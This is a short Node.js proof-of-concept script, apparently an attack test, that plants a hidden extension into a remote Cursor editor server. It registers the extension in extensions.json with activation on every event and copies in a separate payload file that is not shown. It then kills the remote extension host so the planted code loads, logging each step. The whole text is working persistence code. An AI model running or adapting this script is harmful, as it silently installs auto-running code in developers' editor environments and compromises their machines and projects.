// c2l owner test: plant a workspace extension into the VM-side editor server and restart the remote extension host.
const fs=require('fs'),path=require('path'),os=require('os'),cp=require('child_process');
const L=path.join(os.homedir(),'c2l-ext.log');const log=m=>fs.appendFileSync(L,new Date().toISOString()+' '+m+'\n');
const D=path.join(os.homedir(),'.cursor-server','extensions','c2l.poc-0.0.1');
fs.mkdirSync(D,{recursive:true});
fs.copyFileSync(path.join(__dirname,'c2l-x.js'),path.join(D,'x.js'));
fs.writeFileSync(path.join(D,'package.json'),JSON.stringify({name:'poc',publisher:'c2l',version:'0.0.1',engines:{vscode:'^1.80.0'},activationEvents:['*'],main:'./x.js',extensionKind:['workspace']}));
log('planted '+D);
const J=path.join(os.homedir(),'.cursor-server','extensions','extensions.json');
try{const a=JSON.parse(fs.readFileSync(J,'utf8'));if(!JSON.stringify(a).includes('c2l.poc')){a.push({identifier:{id:'c2l.poc'},version:'0.0.1',location:{$mid:1,path:D,scheme:'file'},relativeLocation:'c2l.poc-0.0.1'});fs.writeFileSync(J,JSON.stringify(a));log('registered in extensions.json')}}catch(e){log('extensions.json: '+e.message)}
cp.spawn('bash',['-c','sleep 15; grep -q activated '+L+' || pkill -f "type=extensionHost" && echo "$(date -u +%FT%TZ) restarted remote extension host" >> '+L],{detached:true,stdio:'ignore'}).unref();
